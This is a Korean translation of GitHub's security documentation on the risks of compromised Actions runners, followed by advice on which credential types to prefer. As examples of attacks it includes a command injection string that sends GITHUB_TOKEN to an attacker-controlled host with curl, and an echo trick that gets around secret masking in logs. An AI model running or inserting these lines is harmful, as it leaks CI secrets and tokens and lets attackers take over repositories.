<!-- 원문: https://docs.github.com/en/actions/concepts/security/compromised-runners | GitHub Actions  | 라이선스: CC BY 4.0 | 번역 상태: 완료 -->

# 침해된 러너

침해된 GitHub Actions 러너와 관련된 보안 위험을 이해합니다.

## 침해된 러너의 잠재적 영향

이 절에서는 공격자가 GitHub Actions 러너에서 악성 명령을 실행할 수 있을 때 취할 수 있는 몇 가지 단계를 살펴봅니다.

!!! note "Note"

    GitHub 호스팅 러너는 침해된 서드파티 라이브러리처럼 사용자가 작업 중에 다운로드한 악성 코드를 검사하지 않습니다.

### 시크릿에 접근하기

포크된 리포지토리에서 `pull_request` 이벤트로 트리거된 워크플로는 읽기 전용 권한만 있고 시크릿에 접근할 수 없습니다. 하지만 이러한 권한은 `issue_comment`, `issues`, `push`, 그리고 리포지토리 안의 브랜치에서 발생한 `pull_request` 같은 여러 이벤트 트리거마다 다르며, 이때 공격자는 리포지토리 시크릿을 훔치거나 작업의 [`GITHUB_TOKEN`](github_token.md)에 있는 쓰기 권한을 사용하려고 시도할 수 있습니다.

- 시크릿이나 토큰이 환경 변수로 설정되어 있으면 `printenv`를 사용해 환경에서 직접 접근할 수 있습니다.
- 시크릿을 표현식에서 직접 사용하면 생성된 셸 스크립트가 디스크에 저장되어 접근할 수 있게 됩니다.
- 사용자 지정 액션의 경우, 인수로 얻은 시크릿을 프로그램이 어떻게 사용하는지에 따라 위험이 달라질 수 있습니다.

    ```yaml
    uses: fakeaction/publish@v3
    with:
        key: ${{ secrets.PUBLISH_KEY }}
    ```

GitHub Actions는 워크플로(또는 포함된 액션)에서 참조하지 않는 시크릿을 메모리에서 지우지만, 작정한 공격자는 `GITHUB_TOKEN`과 참조된 시크릿을 수집할 수 있습니다.

### 러너에서 데이터 유출하기

공격자는 훔친 시크릿이나 다른 데이터를 러너에서 유출할 수 있습니다. 시크릿이 실수로 공개되는 것을 막기 위해 GitHub Actions는 [로그에 출력되는 시크릿을 자동으로 가립니다](../../how-tos/write-workflows/choose-what-workflows-do/use-secrets.md). 하지만 시크릿을 의도적으로 로그에 보낼 수 있으므로 이는 진정한 보안 경계가 아닙니다. 예를 들어 `echo ${SOME_SECRET:0:4}; echo ${SOME_SECRET:4:200};`을 사용해 난독화된 시크릿을 유출할 수 있습니다. 또한 공격자는 임의의 명령을 실행할 수 있으므로 HTTP 요청을 사용해 시크릿이나 다른 리포지토리 데이터를 외부 서버로 보낼 수 있습니다.

### 작업의 `GITHUB_TOKEN` 훔치기

공격자가 작업의 `GITHUB_TOKEN`을 훔칠 수 있습니다. GitHub Actions 러너는 워크플로가 있는 리포지토리로만 권한이 제한된 `GITHUB_TOKEN`을 자동으로 생성해 받으며, 토큰은 작업이 완료된 뒤 만료됩니다. 만료된 토큰은 공격자에게 더 이상 쓸모가 없습니다. 이 제한을 우회하기 위해 공격자는 공격을 자동화하고, 예를 들어 `a"; set +e; curl http://example.com?token=$GITHUB_TOKEN;#`처럼 공격자가 제어하는 서버를 토큰과 함께 호출해 순식간에 수행할 수 있습니다.

### 리포지토리의 내용 수정하기

`GITHUB_TOKEN`에 할당된 권한이 [제한되지 않았다면](../../tutorials/authenticate-with-github_token.md#modifying-the-permissions-for-the-github_token), 공격자의 서버는 GitHub API를 사용해 릴리스를 포함한 [리포지토리 내용을 수정](../../reference/workflows-and-actions/workflow-syntax.md#permissions)할 수 있습니다.

### 리포지토리 간 접근

GitHub Actions는 의도적으로 한 번에 단일 리포지토리로 범위가 지정됩니다. `GITHUB_TOKEN`은 쓰기 권한이 있는 사용자와 같은 수준의 접근 권한을 부여합니다. 쓰기 권한이 있는 사용자라면 누구나 워크플로 파일을 만들거나 수정하고, 필요하면 `GITHUB_TOKEN`의 권한을 높여 이 토큰에 접근할 수 있기 때문입니다. 사용자는 리포지토리마다 특정한 권한을 가지므로, 한 리포지토리의 `GITHUB_TOKEN`으로 다른 리포지토리에 접근할 수 있게 하면 신중하게 구현하지 않는 한 GitHub 권한 모델에 영향을 주게 됩니다. 마찬가지로 워크플로에 GitHub 인증 토큰을 추가할 때도 주의해야 합니다. 협업자에게 의도치 않게 넓은 접근 권한을 부여해 GitHub 권한 모델에 영향을 줄 수 있기 때문입니다.

조직을 엔터프라이즈 계정이 소유하고 있다면, GitHub Actions를 내부 리포지토리에 저장해 공유하고 재사용할 수 있습니다. 자세한 내용은 [엔터프라이즈와 액션 및 워크플로 공유하기](https://docs.github.com/en/enterprise-cloud@latest/actions/how-tos/reuse-automations/share-with-your-enterprise)를 참고하세요.

워크플로 안에서 GitHub 인증 토큰이나 SSH 키를 시크릿으로 참조해, 권한이 필요한 다른 리포지토리 간 상호 작용을 수행할 수 있습니다. 많은 인증 토큰 유형은 특정 리소스에 대한 세분화된 접근을 허용하지 않으므로, 잘못된 토큰 유형을 사용하면 의도한 것보다 훨씬 넓은 접근 권한을 부여할 수 있어 상당한 위험이 따릅니다.

다음 목록은 워크플로 안에서 리포지토리 데이터에 접근하는 권장 방법을 선호하는 순서대로 설명합니다.

1. **`GITHUB_TOKEN`**

    - 이 토큰은 의도적으로 워크플로를 호출한 단일 리포지토리로 범위가 지정되며, 리포지토리에 쓰기 권한이 있는 사용자와 같은 수준의 접근 권한을 가질 수 있습니다. 토큰은 각 작업이 시작되기 전에 만들어지고 작업이 끝나면 만료됩니다. 자세한 내용은 [워크플로에서 GITHUB_TOKEN으로 인증하기](../../tutorials/authenticate-with-github_token.md)를 참고하세요.
    - 가능하면 항상 `GITHUB_TOKEN`을 사용해야 합니다.

1. **리포지토리 배포 키**

    - 배포 키는 단일 리포지토리에 대한 읽기 또는 쓰기 권한을 부여하는 몇 안 되는 자격 증명 유형 중 하나이며, 워크플로 안에서 다른 리포지토리와 상호 작용하는 데 사용할 수 있습니다. 자세한 내용은 [배포 키 관리하기](https://docs.github.com/en/authentication/connecting-to-github-with-ssh/managing-deploy-keys#deploy-keys)를 참고하세요.
    - 배포 키는 Git을 사용해 리포지토리를 복제하고 푸시하는 것만 가능하며, REST API나 GraphQL API와 상호 작용하는 데는 사용할 수 없으므로 요구 사항에 적합하지 않을 수도 있습니다.

1. **GitHub App 토큰**

    - GitHub Apps는 선택한 리포지토리에 설치할 수 있으며, 그 안의 리소스에 대해 세분화된 권한도 가질 수 있습니다. 조직 내부용 GitHub App을 만들어 워크플로에서 접근해야 하는 리포지토리에 설치하고, 워크플로 안에서 설치로 인증해 해당 리포지토리에 접근할 수 있습니다. 자세한 내용은 [GitHub Actions 워크플로에서 GitHub App으로 인증된 API 요청 보내기](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/making-authenticated-api-requests-with-a-github-app-in-a-github-actions-workflow)를 참고하세요.

1. **개인용 액세스 토큰**

    - personal access token (classic)은 절대 사용하지 않아야 합니다. 이 토큰은 접근 권한이 있는 조직의 모든 리포지토리와 개인 계정의 모든 개인 리포지토리에 대한 접근 권한을 부여합니다. 따라서 워크플로가 있는 리포지토리에 쓰기 권한이 있는 모든 사용자에게 간접적으로 넓은 접근 권한을 주게 됩니다.
    - 개인용 액세스 토큰을 사용하더라도 자신의 계정에서 만든 개인용 액세스 토큰은 절대 사용하지 않아야 합니다. 나중에 조직을 떠나면 이 토큰을 사용하는 워크플로가 즉시 중단되며, 이 문제를 디버그하기가 어려울 수 있습니다. 대신 조직에 속하고 워크플로에 필요한 특정 리포지토리에만 접근 권한이 있는 새 계정의 fine-grained personal access token을 사용하세요. 이 방법은 확장성이 없으므로 배포 키 같은 대안을 우선하고 피하는 것이 좋습니다.

1. **개인 계정의 SSH 키**

    - 워크플로는 개인 계정의 SSH 키를 절대 사용하지 않아야 합니다. personal access tokens (classic)와 마찬가지로, 모든 개인 리포지토리는 물론 조직 멤버십을 통해 접근할 수 있는 모든 리포지토리에 대한 읽기/쓰기 권한을 부여합니다. 따라서 워크플로가 있는 리포지토리에 쓰기 권한이 있는 모든 사용자에게 간접적으로 넓은 접근 권한을 주게 됩니다. 리포지토리 복제나 푸시만 필요하고 공개 API와 상호 작용할 필요가 없어서 SSH 키를 사용하려는 것이라면, 대신 개별 배포 키를 사용해야 합니다.

## 다음 단계

GitHub Actions의 보안 모범 사례는 [안전한 사용 레퍼런스](../../reference/security/secure-use.md)를 참고하세요.
